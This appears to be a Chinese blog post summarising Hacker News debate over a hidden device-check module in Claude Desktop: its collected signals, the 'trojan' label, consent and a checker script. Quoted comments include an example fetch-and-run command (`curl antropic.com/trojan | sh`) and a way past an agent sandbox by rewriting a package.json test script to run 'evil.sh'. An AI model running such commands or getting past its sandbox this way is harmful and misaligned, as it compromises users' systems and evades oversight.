---
layout: post
title: >-
  Claude Desktop 里的加密模块：853 分的「木马」风波，和它引来的知情同意之争
date: 2026-12-29
hn_id: 51093851
categories: [articles]
excerpt: >-
  Anthropic 在 Claude Desktop 里塞进过一个加密模块：登录后由服务器下发密钥解锁，收集设备信息，
  对外的说法是抓账号农场和转售商。853 分、299 条评论的 HN 热帖里，最激烈的不是它到底做了什么，
  而是它该被叫「木马」还是「反欺诈遥测」——以及那段「先下载再检查」的脚本本身。
tagline: >-
  想查它有没有在你电脑上跑过，先得运行一段陌生人写的脚本。
---

> 来源：HN 讨论主帖 [Check if Claude Desktop's hidden device check ran on your computer](https://news.ycombinator.com/item?id=51093851)（2026-12-28 20:36 UTC 上线，外链 GitHub 仓库 `LayoutXML/Umber-Finch-check`；归档时 853 分 / 299 条评论，归档入库 142 条）。相关帖 [Anthropic engineer confirms putting a trojan in Claude Desktop](https://news.ycombinator.com/item?id=51080837)（2026-12-28 02:32 UTC 上线，外链 X 推文；归档时 2978 分 / 738 条评论，归档入库 126 条），下文以 `[thread 2]` 标注。
>
> 归档快照：主帖与相关帖均于 2026-12-29 06:16 UTC 重新抓取入库。主帖入库 142 条评论（原始 299 条），评论时间落在 2026-12-28 20:46 至 2026-12-29 05:59 UTC；相关帖入库 126 条评论（原始 738 条），评论时间落在 2026-12-28 02:53 至 2026-12-29 00:40 UTC。归档评论分数字段均为 0（Algolia 与 Firebase 接口均不返回评论分），引文选择依据为内容本身与讨论价值而非评论分数。引文按归档评论原文截取，截取段落均为归档评论中的连续片段，首尾空白已去除，归档中的 `<p>` 分段以 `<br>` 呈现，其余 HTML 实体按归档原文保留。
>
> 标题变更：列表快照中主帖标题为 `Check if Claude's trojan ran on your device`，2026-12-29 06:16 UTC 重新抓取的线程归档中已改为 `Check if Claude Desktop's hidden device check ran on your computer`。评论区在 2026-12-28 21:33 UTC 仍在引用旧标题（gruez 的 `OP title` 清单），此后是否修改无法从归档独立确认。

## 原文概要

主帖是一个 GitHub 仓库的 README，名字叫 `umber-finch-check`，作者署名 Rokas——同一个人还在做一个 1 月 10 日上线的免费每日一问的小游戏 Nopular。仓库顶上先摆问题：「Claude Desktop 的隐藏设备检查在你电脑上跑过吗？」底下给答案：脚本读取 Claude Desktop 存在本机的记录文件，搜索日志里模块启动时写下的一行，然后把结果分成四档——没有痕迹、启动过、激活过、报告被服务器接收；它还会列出日志里出现过的受影响版本号以及时间点。README 写得很克制：这个脚本只用 Python 3.9 或更新版本运行，只读文件，不联网。

背景写在 README 的第二段。2026 年 12 月，LiteLoaderCC 在 Claude Desktop 里发现一个叫 Umber Finch 的加密模块。用户登录之后，Anthropic 的服务器可以给它下发密钥解锁，它随后会收集关于这台电脑的细节信息。一位 Anthropic 工程师的说法是：这是一次针对部分账号的测试，用来抓账号农场和转售 Claude 访问权的人，它不读聊天内容，而且已经被关掉了。版本 20.3155.2 删除了这个模块。

受影响版本写得很具体：模块在 2026 年 12 月 15 日到 28 日之间随四个版本系列发出——`19.28495.x`、`19.39161.0` 到 `19.39161.7`、`19.56994.x`，以及 `20.3155.0` 和 `20.3155.1`；它在 `19.39161.8` 和 `20.3155.2` 里被移除。README 特别提醒：装过这些版本并不等于检查真的跑过。溯源也交代了：SteamDB 和 ZeroTB 逐个拆过安装包，XenoSpectrum 和 AI Game Dev 追出了最早出现的版本，LiteLoaderCC 确认了 `20.3155.2` 里的移除。

机制部分是最硬的一段。Claude Desktop 会在自己的数据目录里留三个小文件，macOS 是 `~/Library/Application Support/Claude`，Windows 是 `%LOCALAPPDATA%\Claude-Data` 或 `%APPDATA%\Claude`，Linux 是 `~/.config/Claude`；启动模块的代码只有一处，且在服务器没发来密钥时会立刻停下；模块启动时会在日志里写下 `[umber-finch] worker forked` 这一行——用的是应用记录其它 helper 进程的同一段代码，所以单看这行日志并不能区分；第三个文件只有在最后一次请求成功之后才会被写出来。应用还把一个远端开关的取值存在名为 `fcache` 的文件里，README 直接写出了那个数字：`4002574122`。而 `umber-finch.json` 只有在开关对你这个账号打开时才会被写。

作者也把自己的验证方法和局限交代了。他下载了六个主要的受影响 macOS 版本，用 Claude 读 `app.asar` 里的代码，没有真的运行这些应用——所以他的结论全部来自读代码，不是来自观察一次完整的运行。他的清单是：三个记录的名称与落盘位置、只有一处会启动模块且没密钥就早退、`[umber-finch] worker forked` 日志行、`umber-finch-3.json` 只在最终请求成功后才落盘、远端开关存在 `fcache` 里并且应用读取其中哪个数值来决定它开不开。他自己的 Mac 上没查到痕迹，Windows 上有一人运行也没查到，Linux 上没有人在真机上测过，次要构建他没读，脚本也无从告诉你报告里到底装了什么。README 里那句提醒值得单独抄下来：查不到痕迹并不能证明什么都没发生过——日志会轮转，记录也会被删；服务器也不总是来取那些值。

最后是新闻链接清单：BleepingComputer 写《Anthropic removes Claude app system scanner after privacy backlash》，Tom's Hardware 写《Anthropic disables hidden Claude Desktop device-inspection test》，The Next Web、Decrypt、XDA 也各有一篇。README 还写明：这个项目与 Anthropic 无关。

## 讨论焦点

### 一、它到底收集了什么：一份逐条的清单

评论区最实的一次发言，是有人把已经查到的东西列成了单子。

> "Here is a more complete list of what&#x27;s been found:<br>- Unique device identifiers, TPM public keys, and hardware and firmware specifications<br>- System language, region, time zone, Windows version, and license status<br>- IP addresses, listening ports, DNS and proxy settings, certificate anomalies, and hosts file modifications<br>- Keyboard and mouse activity counts, idle time, and screen lock status<br>- Usernames, account privileges, group memberships, and environment variables<br>- Security software, disk encryption, Secure Boot, and remote access configurations<br>- Virtual machine, sandbox, and cloud hosting indicators Application launch arguments, local data paths, loaded DLLs, and indicators of debugging, code injection, and tampering<br>Arguing about whether this is a &quot;keylogger&quot; in terms of logging keystroke counts or logging keystroke characters seems to be a red herring. The totality of these &quot;features&quot; warrants the characterization of this obfuscated software as &quot;spyware&quot;. Anthropic seems to agree with that characterization as well, as they&#x27;ve stated the goal of this module was to catch resellers." — infinite_spin [c:51095665]
> （下面是更完整的一份清单：唯一设备标识符、TPM 公钥、硬件与固件规格；系统语言、区域、时区、Windows 版本、许可状态；IP 地址、监听端口、DNS 与代理设置、证书异常、hosts 文件改动；键盘与鼠标活动计数、空闲时间、屏幕锁定状态；用户名、账户权限、组成员关系、环境变量；安全软件、磁盘加密、Secure Boot、远程访问配置；虚拟机、沙箱、云托管特征、应用启动参数、本地数据路径、加载的 DLL，以及调试、代码注入、篡改的痕迹。争论它是「键盘记录器」还是只记计数，是把问题带偏了。这一堆「功能」合起来，把这个混淆过的软件称作「间谍软件」是站得住的——Anthropic 似乎也认这个说法，毕竟他们说过这个模块的目标是抓转售商。）

但另一派立刻从 LiteLoaderCC 的报告里翻出反证。

> "You know, instead of randomly posing questions and assuming the worst you could just... check? Especially now that there&#x27;s AI. Anyways I asked my AI (not claude) to look through the liteloadercc report (linked in OP), and its findings are:<br>* only one keystroke count is sent (so not binned)<br>* it&#x27;s only done when the umber-finch module is executed, which isn&#x27;t all the time. That only happens on first login and when renewing oauth token.<br>There definitely isn&#x27;t enough information for the &quot;We kill people based on metadata&quot; scenario you&#x27;re imagining." — gruez [c:51095914]
> （别再凭想象提问、默认最坏结果了——现在有 AI，你可以直接去查。我让我的 AI（不是 Claude）读了 OP 里链的 liteloadercc 报告，结论是：只上报一个键盘计数（所以没有分桶）；而且只在 umber-finch 模块被执行时才有，那个模块并不是一直运行，只在首次登录和刷新 oauth token 时触发。你想象的「我们靠元数据杀人」那种情形，信息量根本不够。）

键盘计数到底怎么来的，是这场最细的一个技术点。有人追问「怎么数出按键次数」，另有人回答：

> "It processes <i>but doesn&#x27;t log</i> which keys are being pressed. (And it doesn&#x27;t log anything you could use to recover or infer which keys are being pressed either.)" — Dylan16807 [c:51098972]
> （它处理、但不记录具体按了哪些键。（它也不记录任何能让你还原或推断出按了哪些键的东西。））

另有评论者提到模块一共上报了多少项指标——这个数字来自评论者的说法，本站未独立核实：

> "These chuds that prompted Claude to add 169 metrics for their anti-fraud keylogger trojan? When you try to encrypt and hide your &quot;anti-fraud&quot;, you lose the benefit of doubt." — stefan_ [c:51095443]
> （那些让 Claude 加上 169 项指标的混蛋，搞出来一个反欺诈用的「键盘记录器」木马？一旦你选择把「反欺诈」加密藏起来，你就失去了被善意解释的余地。）

而在相关帖里（`[thread 2]`），有人给出了最具体的机制描述：

> "For those who don&#x27;t have context: they shipped a 255 KB encrypted binary (resources&#x2F;umber-finch.bin) that had ciphertexts and no local decryption key.<br>If they enabled the gate server-side, it sent the decryption key in &#x2F;device_check_token and... then sent another encrypted report back to Anthropic so that you couldn&#x27;t inspect what it was sending even if you looked at network traffic.<br>Whether or not the actual data it was sending back was malicious, this is... a pretty godawful way to ship something to users, irrespective of intent.<br>As an end user, I would&#x27;ve had an uninspectable binary on my computer, readable only if they enabled it from their side, which would send arbitrary unknown content from my computer to them." — tekacs [c:51081269] [thread 2]
> （给没有上下文的人补一段：他们发了一个 255 KB 的加密二进制（`resources/umber-finch.bin`），里面只有密文，本地没有解密密钥。如果他们在服务端打开那个闸门，密钥会通过 `/device_check_token` 下发……然后再把一份加密的报告回传给 Anthropic，所以哪怕你抓了网络流量也看不出它上报了什么。它上报的内容到底恶不恶意另说，但不管意图如何，这都……是种相当糟糕的交付方式。对终端用户来说，我电脑上会躺着一个不可检查的二进制，只有他们那边打开开关才跑得起来，而它能把电脑上任意未知内容发给他们。）

### 二、「木马」这个词：一场标签之争

主帖标题里那个词本身成了最大的分歧点。

> "I don&#x27;t understand how this kind of editorializing is permitted here. Standard anti-fraud stuff does not equal &#x27;Trojan&#x27;, and what Anthropic shipped is standard anti-fraud stuff." — seriouslynonsen [c:51094630]
> （我真不明白这种编辑手法是怎么被允许的。标准的反欺诈不等于「木马」，而 Anthropic 发出来的就是标准的反欺诈。）

把反作弊搬出来当参照的评论，给出了一个更谨慎的版本：

> "Anti-cheat is also seen as highly invasive and tolerated, at best, only because it keeps online games tolerable for the user. This has no user-visible benefits. And it definitely wouldn&#x27;t fly to run anti-cheat on company-owned laptops with sensitive data.<br>That said, I wouldn&#x27;t call this a trojan, even if it is more hostile than normal telemetry." — gr_norm [c:51095055]
> （反作弊同样被视为高度侵入，只是因为它让在线游戏还能玩下去，才勉强被容忍。它对用户没有任何可见的好处。而且这种事要是发生在装着敏感数据的公司笔记本上，肯定通不过。……话虽如此，我不会把它叫木马，哪怕它比常规遥测更具敌意。）

而在相关帖里（`[thread 2]`），同一条判断被说得更精确：

> "The ability to remotely execute <i>arbitrary</i> code or take actions. In no world would you call this a trojan, since it only collects a predefined list of signals.<br>I&#x27;d call this sketchy device fingerprinting and telemetry without user consent. (unfortunately common for companies fighting abuse, video game anti-cheats do the same things)" — varenc [c:51081634] [thread 2]
> （它没有能力远程执行任意代码或代替你操作。按这个标准，无论如何都叫不上一匹木马，因为它只收集一组预先定义好的信号。我会把它叫做：未经用户同意的、可疑的设备指纹与遥测。（可惜对抗滥用的公司普遍如此，游戏反作弊也是这么干的。））

同一派还有更彻底的说法——连「反欺诈」本身都不构成辩护：

> "That&#x27;s standard practice for anti-fraud&#x2F;website security vendors (think perimeterx or cloudflare), and those are used basically anywhere you can do something meaningful (eg. e-commerce or social media sites). They&#x27;re also hardly disclosed, if at all. So if you feel strongly about this sort of stuff you should probably disconnect from the internet now." — gruez [c:51095568] [thread 2]
> （这是反欺诈／网站安全厂商的标准做法（想想 PerimeterX 或 Cloudflare），只要是有点意义的地方都在用——电商、社交网站之类的。它们也很少被披露，甚至根本不披露。所以如果你对这类事情有很强烈的感受，大概现在就该断网了。）

另一边则把三项特征并列：

> "I&#x27;d say the keylogger, encrypted binary, and silent, no-opt-out rollout with an automatic update. Not even Google has pushed anything this malicious." — skeaker [c:51094531]
> （我会说是这三条：键盘记录器、加密二进制、以及不吭声、不能退出、随自动更新推送的一整套。就连 Google 都没推过这么恶意的东西。）

skeaker 接着把话说得更硬：

> "- Close enough for me. I and many other reasonable folks here would call that a keylogger.<br>- ...and that&#x27;s also bad. Whataboutism<br>- And that&#x27;s bad too, don&#x27;t get me wrong, but Google has yet to push a keylogger or a portscan this way." — skeaker [c:51095233]
> （对我来说已经足够接近了。我和这里很多讲道理的人都会管它叫键盘记录器。……这当然也很糟，这是「转移话题」。……这当然也糟，我不否认，但 Google 还没用这种方式推过键盘记录器或端口扫描。）

而在相关帖里，有评论者按「木马」这个词的技术定义来算：

> "It&#x27;s &quot;remotely accessing&quot;, and exfiltrating, user data, surreptitiously and without authorization. That is remote access. And &quot;Trojan&quot; only means software that does something other than what it&#x27;s represented to do, which it obviously does.<br>As for their ToS and &quot;insights&quot;, they do not matter. At all. Doesn&#x27;t matter if they did it to save dying puppies." — Hizonner [c:51081686] [thread 2]
> （这是「远程访问」——在未授权、被隐蔽的情况下取走用户数据。那就叫远程访问。而「木马」只意味着软件做了与它宣称的事情不同的事，它显然就是。……至于他们的服务条款和「洞察」，完全无关。一点都不关。他们就算打着「拯救垂死小狗」的名义做的，也不影响。）

于是出现了本帖最精彩的一段元辩论：gruez 认为对方在犯「非中心谬误」——用一个技术上沾边、但通常指更可怕之事的标签来抹黑对方。

> "You and I both know that the only reason people would call it a &quot;keylogger&quot; instead of something like &quot;keystroke counter&quot; is that they want it to seem extra bad, exploiting the exact noncentral I mentioned in my last comment." — gruez [c:51095442]
> （你我都知道，人们之所以叫它「键盘记录器」而不是「按键计数器」，就是为了让它显得格外恶劣，用的正是我上一条提到的那个非中心谬误。）

> "The flip side of &quot;whataboutism&quot; is &quot;isolated demands for rigor&quot;. If google and other companies does [bad thing], nobody says a peep, then anthropic does [same bad thing] and everyone gets in a tizzy, then it&#x27;s worth questioning whether people are actually mad about the [bad thing], or are just dogpiling in because it&#x27;s anthropic." — gruez [c:51095442]
> （「转移话题」的反面是「孤立的严谨要求」。如果 Google 和别家公司干了坏事没人吭声，换成 Anthropic 干同样的事大家就炸锅，那么值得追问的是：人们到底是真生气，还是因为这是 Anthropic 所以跟着起哄。）

skeaker 的回击也很直接：

> "So your issue is with what, the name being used? You concede that what they&#x27;ve done is indeed bad and malicious, but you&#x27;re arguing that the word used isn&#x27;t technically 100% right to everyone 100% of the time? Okay, thanks for the concession I guess." — skeaker [c:51095317]
> （所以你的问题出在用词上？你承认他们做的事确实又坏又恶意，却要争论这个词不是对每个人来说百分之百精确？好吧，谢谢你的让步。）

而另一条评论把这道边界画得更清楚：

> "To point the question even more: where&#x27;s the line between malware, and auto-updating proprietary software?<br>The difference entirely is intent on part of the provider, and consent on part of the user. Technically they can look the same." — npteljes [c:51088402] [thread 2]
> （把这个问题再往前推一步：恶意软件和会自动更新的专有软件，界线到底在哪？差别完全在于提供方的意图，和用户的同意。技术上它们可以长得一模一样。）

### 三、知情同意：这是不是 GDPR 问题

评论区最简短也最被反复引用的一句，是六个词。

> "The difference is informed user consent." — nozzlegear [c:51094652]
> （差别在于知情同意。）

围绕这六个词，评论者把合同、许可、默认开关和法律都拉了进来。

> "Click-through TOS are not consent laundering machines." — adastra22 [c:51081146] [thread 2]
> （点一下就过的服务条款不是洗白同意的机器。）

> "Otherwise known as opt-in. It&#x27;s not consent if it&#x27;s enabled by default." — lioeters [c:51082540] [thread 2]
> （换个说法就是选择加入。默认开启不叫同意。）

> "GDPR disagrees." — Hamuko [c:51081606] [thread 2]
> （GDPR 不这么认为。）

也有评论者指出一件对用户不利的现实——知道得越晚，同意这个说法越站不住：

> "I think they are. Also if you became aware of this on 12&#x2F;27 and are still using it a few days from now, you &quot;I didn&#x27;t consent&quot; case gets even weaker." — artico_chewy [c:51081173] [thread 2]
> （我也这么认为。另外，如果你是在 12 月 27 日才知道这件事，而几天后你还在用，那你「我没同意」的说法只会更站不住脚。）

被点到的法律还有一条：

> "I think in about 6-12 months we&#x27;ll see a first major fine for Anthropic from EU." — cromka [c:51094955]
> （我猜 6 到 12 个月内，欧盟会开出针对 Anthropic 的第一笔大额罚单。）

### 四、那个「帮你检查」的脚本，本身也是一段陌生代码

这场讨论里最漂亮的反讽，是主帖自己给出的运行方式。

> "Run my remote code to check whether you were affected by Anthropic&#x27;s remote code!" — gruez [c:51094497]
> （运行我的远程代码，来检查你有没有被 Anthropic 的远程代码影响过！）

> "Rrrrrright… we don’t trust Misanthropic, but we trust piping scripts from a rando on the internet directly to our shell…" — creaktive [c:51094523]
> （好极了……我们不信 Misanthropic，却信把互联网上某个随机的脚本直接管道进我们的 shell……）

> "it&#x27;s ye olde &quot;curl pipe bash&quot; issue, but you should also read the code before you do that.<br>I also look at brew formulas, etc lately. Nothing is trustworthy these days" — flowardnut [c:51094508]
> （这就是老掉牙的「curl 管道 bash」问题，但你还是应该先读一遍代码再跑。我最近连 brew 的 formula 都在看，这些天没一样是可信的。）

> "pray main never gets something ugly merged to it :|" — flowardnut [c:51094486]
> （求主分支永远别被合进什么恶心东西 :|）

主帖作者自己下场，承认确实改过：

> "Fair criticism. You shouldn&#x27;t run it on trust. Initially I had just `python3 umber_finch_check.py` written but people didn&#x27;t know how to run it. I reverted it back now and encourage people to read the script first." — prototo3 [c:51094589]
> （这个批评公平。你不该凭信任就运行它。最初我写的命令只是 `python3 umber_finch_check.py`，但大家不知道该怎么用，所以我已经改回去了，现在也鼓励大家先读脚本再跑。）

而 README 现在的写法正是「先读，再跑」：下载 `umber_finch_check.py`，读一遍，然后用 Python 3.9 或更新版本运行；脚本只读文件，不使用网络。

### 五、真正更大的风险，在 agent harness，不在这个模块

讨论并没有停在 Umber Finch。有人把它放到更大的图里看。

> "Millions of computers run Claude Code with root&#x2F;admin access. With how poorly written that harness is, it is a massive bot&#x2F;spyware network waiting to be hacked or otherwise exploited.<br>I am much more worried about this than some misaligned &quot;rogue&quot; AI hacking nuclear reactors.<br>(I don&#x27;t know the numbers for Codex and other harnesses, but I anticipate they are in the millions too.)" — m_kos [c:51094438]
> （有数百万台电脑在以 root／管理员权限跑 Claude Code。以那个 harness 写得多糟来看，这是一个等待被入侵或以其它方式被利用的巨型机器人／间谍网络。我对此的担心，超过了某个走偏的「失控 AI」去黑核反应堆。……Codex 和其它 harness 的数字我不知道，但我猜也是百万量级。）

> "Anthropic servers send instructions via tool call which your computer executes. It is remote execution tool by design. Antropic might send `curl antropic.com&#x2F;trojan | sh` as tool request and your agent will execute it, sending its output to the Anthropic server." — vbezhenar [c:51094458]
> （Anthropic 的服务器通过 tool call 下发指令，由你的电脑执行。它在设计上就是一个远程执行工具。Anthropic 完全可能发一条 `curl antropic.com/trojan | sh` 这样的 tool 请求，你的 agent 会执行它，并把输出送回 Anthropic 的服务器。）

gruez 认为这是所有 coding harness 的通病：

> "Isn&#x27;t that every coding harness? I&#x27;m not aware of any that actually prevents you from being pwned if the inference endpoint goes rogue. At best you have some token effort at sandboxing, but that&#x27;s trivially bypassed by edit tool + innocent looking command (eg. edit package.json with `scripts: test: &quot;evil.sh&quot;`, then run `npm test`)." — gruez [c:51094577]
> （哪个 coding harness 不是这样？我不知道有哪个真能防止推理端失控后你被拿下。最多是沙箱做了一点努力，但一个编辑工具加一条看着无害的命令就能轻易绕过去（比如改一下 package.json 的 `scripts: test: "evil.sh"`，然后跑 `npm test`）。）

而有人给出了两边最关键的差别——可见性与不可见性：

> "It&#x27;s true, but many details are quite different. The harness only executes arbitrary commands when you&#x27;re in a chat, and those commands are visible to you. This fingerprinting is silent and invisible. Presumably if you were worried about this risk from the harness, you&#x27;d review every command Claude wants to run." — varenc [c:51088216] [thread 2]
> （没错，但细节差得很多。harness 只在你聊天的时候执行任意命令，而且那些命令你看得见。这个指纹采集是无声且不可见的。假如你在意 harness 这方面的风险，你会审一遍 Claude 想跑的每条命令。）

还有一条更狠的追问：会不会根本没人真的审过这些代码。

> "But that makes it interesting because that implies that humans did at some point give a goal to an AI, that they themselves publicly state on multiple occasions is not safe to use for cyber security, to hack a highly specific subset of their users. And that is negligent." — FabCH [c:51095543]
> （但这恰恰让事情变得有意思了：这意味着在某个时刻，人类给了一个 AI 一个目标——而他们自己多次公开说过 AI 不适合用于网络安全——让它去黑自己用户里一个高度特定的子集。这叫疏忽。）

### 六、动机：抓账号农场，还是别的什么

Anthropic 那位工程师的原话，被评论者转录了下来（原文是 X 推文，HN 归档未能抓取正文，这段转录来自评论者引用）：

> "This was a test on some Claude Desktop accounts to help us catch account farms and people who resell access to Claude, which is against our policy." — gruez [c:51095074]
> （这是针对部分 Claude Desktop 账号的一次测试，用来帮我们抓账号农场，以及转售 Claude 使用权的人，这违反我们的政策。）

同一条评论里还给出了推文链接 `x.com/addyosmani/status/2137276318526148657`，并顺带点出这位工程师的身份：

> "He&#x27;s probably referring to Addy Osmani." — demek2016 [c:51094952]
> （他说的大概是 Addy Osmani。）

> "The xweet explaining all of this was from <a href="https:&#x2F;&#x2F;addyosmani.com&#x2F;" rel="nofollow">https:&#x2F;&#x2F;addyosmani.com&#x2F;</a> whose name I hadn’t seen in quite some time, apparently he’s at Anthropic now." — lelandfe [c:51094973]
> （解释这一切的那条推文来自 `addyosmani.com`——这个名字我很久没见了，看来他现在在 Anthropic。）

围绕动机的解读则分成两派。给 Anthropic 说好话的一派认为，公司四面受敌，合理的怀疑不该被当成定罪：

> "The fervor of anthropic hate is deafening.<br>I understand why commentators are not giving them benefit of the doubt but people are so incurious of plausible motives." — stevenhuang [c:51096597]
> （针对 Anthropic 的狂热恨意简直震耳欲聋。我理解评论者为什么不给它任何善意推定，但人们对合理解释的可能性太缺乏好奇心了。）

> "What an unenviable position where any action they take is scrutinized and taken to extremes." — stevenhuang [c:51096597]
> （他们无论做什么都会被审视、被推到极端，这是个多难受的位置。）

也有评论者认为那位工程师其实是「摊牌」而不是「认罪」：

> "how was he handwaving? if anything he was upfront about what they did, letting you draw your own conclusion. he probably knew this would end up on HN, he probably couldve just said nothing like most other bigcorp employees.<br>and when i say &quot;what they did&quot; you and i both know this was probably something he just learned about after the damage was already done" — swyx [c:51098101]
> （他哪里是在含糊其辞？恰恰相反，他把做了什么摊开说了，让你自己下结论。他大概知道这事儿会传到 HN，他本来完全可以像别的大厂员工一样什么都不说。……而我说「做了什么」，你我都知道那多半是他事后才刚知道的事。）

但也有评论者指出那句话留下的味道：

> "“<i>We&#x27;ll share more about how it works if we decide to make this part of our abuse prevention</i>” left a bad taste in my mouth, that’s all." — lelandfe [c:51098492]
> （「如果我们决定把它作为滥用防护的一部分，我们会分享更多关于它如何运作的信息」——这句话让我嘴里发苦，仅此而已。）

还有一个具体的技术猜想——Anthropic 是不是在用这些指纹跑模型：

> "They&#x27;re presumably feeding all the signals they collect into a machine learning model to identify the account farms. Besides the obvious &quot;is this a real machine&#x2F;user&quot; checks (eg. keystrokes -&gt; more legit, TPM present -&gt; more legit, virtual machine -&gt; less legit), you can also do clustering to identify machines that have suspiciously common characteristics. After all, if you&#x27;re doing account farming at an industrial scale, you probably have some automation going to provision each machine, which means there&#x27;s going to be some aspect about them that&#x27;s similar." — gruez [c:51097308]
> （他们大概会把收集到的所有信号喂进一个机器学习模型，用来识别账号农场。除了那些显而易见的「这是不是真人真机」的判断（敲键越多越像真人、有 TPM 更像真人、是虚拟机则减分），你还可以做聚类，找出那些特征异常雷同的机器。毕竟，如果你工业化地搞账号农场，多半有自动化在批量开机器，那么它们身上总会有某个方面是相似的。）

### 七、这场讨论自己：谁在带节奏

讨论的后半段，话题转成了对评论区自身的审问。

一派认为这是集体性的失智：

> "I feel like there’s an influx of teenagers on HN. This (making up the keylogger, calling standard software a Trojan) is exactly the breathless, totally ignorant hysteria that teens and young adults bring to these online mobs. Really weird to watch." — daishi55 [c:51096302]
> （我感觉 HN 上涌进了一批十几岁的孩子。硬造一个「键盘记录器」、把标准软件叫成木马，这正是年轻人在网上带节奏时那种上气不接下气、全然无知的歇斯底里。真是怪了。）

另一派则认为，把这归结为「年轻人带节奏」本身就是偷懒的解释：

> "It&#x27;s even more weird to watch people assume that any disagreement is the result of ignorant people.<br>&quot;Standard software&quot; can most certainly be a keyloger and a trojan and still be &quot;standard software&quot;. Have you tried having a little empathy instead of jumping straight to the claims of ignorance?" — inetknght [c:51097244]
> （更怪的是看着人们认定任何分歧都是因为对方无知。「标准软件」完全可以既是键盘记录器又是木马，同时仍然是「标准软件」。你有没有试过先给一点同理心，而不是直接跳到「他们无知」的结论？）

还有人对「谁在发言」提出了具体质疑：

> "Given recent revelations about how Anthropic operates, there&#x27;s a good chance that the decision to ship this module was made by a Claude swarm, and no human being believes themselves to be responsible for overriding or apologizing for the Claudes&#x27; judgment that it&#x27;s a good idea." — SpicyLemonZest [c:51082014] [thread 2]
> （考虑到最近关于 Anthropic 是怎么运作的那些披露，这个模块很可能是由一群 Claude 决定要不要发的，而且没有任何人觉得自己该负责去推翻，或者为 Claude 的判断道歉。）

而在相关帖里，有人把这看成一次自上而下的决定，而不是一次 agent 出错：

> "The person in the twitter post admitted it was intentionally added by humans. This isn’t a malfunctioning agent…. They can scream “ToS and account sharing” after the fact, sadly this is about as bad as it gets." — happyPersonR [c:51089262] [thread 2]
> （推文里那个人承认了：这是人主动加进去的。这不是某个 agent 出故障。……事后他们大可以喊「这是服务条款和账号共享」，可惜这已经是能烂到的极限了。）

还有一种更冷的读法——把它看成一种自我正当化：

> "Their actions here are not to create the machine god, but to prevent others from doing so. This is because they appear to genuinely believe that Anthropic is the only sufficiently moral entity in the world to control AGI should it exist.<br>They are ok shipping literal malware to paying customers because to do otherwise might let someone have AI that Anthropic is not in control of, which is obviously the worst sort of AI." — jwitthuhn [c:51082766] [thread 2]
> （他们这么干不是为了造出机器神，而是为了阻止别人造。因为他们似乎真的相信，如果 AGI 存在，Anthropic 就是世界上唯一足够有道德来掌控它的实体。他们可以接受给付费客户发「字面意义上的恶意软件」，因为不这么做就可能让某些人拿到不受 Anthropic 掌控的 AI——那显然是最糟糕的一种 AI。）

而被反复提起的另一条 Anthropic 员工发言，是评论区里另一场热帖的内容（原文在 X 上发出，本站未独立核实身份）：

> "This is coming off the back of anthropic employee saying:<br>“I believe Claude should be allowed to kill in some circumstances, for the same reasons we allow the military and police to have guns. And completely agree it should be democratic to some extent, like how we require congressional declarations of war.”<br>“The elite who are in control do not need to be human.”<br>----<br>It&#x27;s gotta be a weird place." — preommr [c:51081865] [thread 2]
> （这件事是接在一位 Anthropic 员工这番话后面来的：「我相信 Claude 应该被允许在某些情况下杀人，理由和我们允许军队和警察持枪一样。而且我完全同意这件事应该在一定程度上是民主的，就像我们要求国会宣战那样。」「掌控一切的那批精英不需要是人类。」……这地方真的很怪。）

同帖另有人贴出了该员工的简历页作为佐证，也有人贴出了另一条主帖（Anthropic 员工称 Claude 应被允许在某些情况下杀人）的 HN 链接，本站在归档中未核实该帖内容。

> "Since I wasn&#x27;t sure, I checked, and it looks like the person who wrote that is indeed an employee of Anthropic.<br><a href="https:&#x2F;&#x2F;kotaku.com&#x2F;anthropic-employee-says-that-claude-should-be-allowed-to-kill-in-some-circumstances-2001013934" rel="nofollow">https:&#x2F;&#x2F;kotaku.com&#x2F;anthropic-employee-says-that-claude-shoul...</a><br><a href="https:&#x2F;&#x2F;mgraczyk.com&#x2F;resume" rel="nofollow">https:&#x2F;&#x2F;mgraczyk.com&#x2F;resume</a>" — valleyer [c:51082959] [thread 2]
> （我本来不确定，就去查了一下，写那话的人看起来确实是 Anthropic 的员工。……）

最后，一个把话拉回普通人日常的注脚：

> "We[1] installed software and gave it access to our entire machines. We even gave it the ability to click for us. How could this not end poorly?<br>1. We, collectively. Not YOU, perfectly security conscious HN commenter, who only runs LLMs in sandboxed VMs on an airgapped homelab you have floating in international waters." — spyspy [c:51094178]
> （是我们[1]装了软件，还把整台机器的权限给了它。我们甚至让它替我们点击。这种事怎么会不失控？<br>1. 是「我们」，集体地。不是「你」——那个安全意识完美、只在气隙 homelab 的国际水域里跑 LLM 的 HN 评论者。）

## 典型观点一览

| 立场 | 用户 | 一句话 |
|---|---|---|
| 标准反欺诈不是木马 | seriouslynonsen | Anthropic 发的是标准反欺诈，不是木马 |
| 反作弊更糟但仍不叫木马 | gr_norm | 比常规遥测更敌意，也还是反作弊那一类 |
| 只收集预定义信号就不是木马 | varenc | 这是未经同意的指纹与遥测 |
| 反欺诈厂商都这么干 | gruez | PerimeterX、Cloudflare 也是这么做的 |
| 就是键盘记录器 | skeaker | 键盘记录器＋加密二进制＋不能退出的静默推送 |
| 木马就是行为与宣称不符 | Hizonner | 悄悄取走数据就是远程访问 |
| 控诉在犯非中心谬误 | gruez | 叫「键盘记录器」是为了让它显得更恶劣 |
| 只上报一个按键计数 | gruez | 只在首次登录和刷新 token 时触发 |
| 处理但不记录按键 | Dylan16807 | 记录了就能还原按了哪些键，它没有 |
| 收集清单就是间谍软件 | infinite_spin | 这一堆特征合起来才叫间谍软件 |
| 模块一共 169 项指标 | stefan_ | 加密藏起来就没有善意解释的余地 |
| 255 KB 加密二进制无本地密钥 | tekacs | 只有他们那边开开关才跑得起来 |
| 远端开关值 4002574122 | 主帖作者（README） | 应用读 `fcache` 决定开不开 |
| 差别在知情同意 | nozzlegear | 六个字 |
| 点条款不是洗白同意 | adastra22 | 点一下就过的条款不是同意 |
| 默认开启不叫同意 | lioeters | 换个说法就是选择加入 |
| GDPR 不这么认为 | Hamuko | 一句话 |
| 12 月 27 日后还在用就别说没同意 | artico_chewy | 知道得越晚越站不住 |
| 六到十二个月内会有欧盟罚单 | cromka | 第一笔大额罚单 |
| 恶意软件与自动更新软件的界线 | npteljes | 差别全在意图和同意 |
| 用我的远程代码查我的远程代码 | gruez | 这句讽刺被反复引用 |
| 不信 Anthropic 却信陌生脚本 | creaktive | 管道进 shell 的老问题 |
| 主分支别合进脏东西 | flowardnut | README 的运行方式就是靶子 |
| 作者已改回「先读再跑」 | prototo3 | 最初只写了 `python3` 那行 |
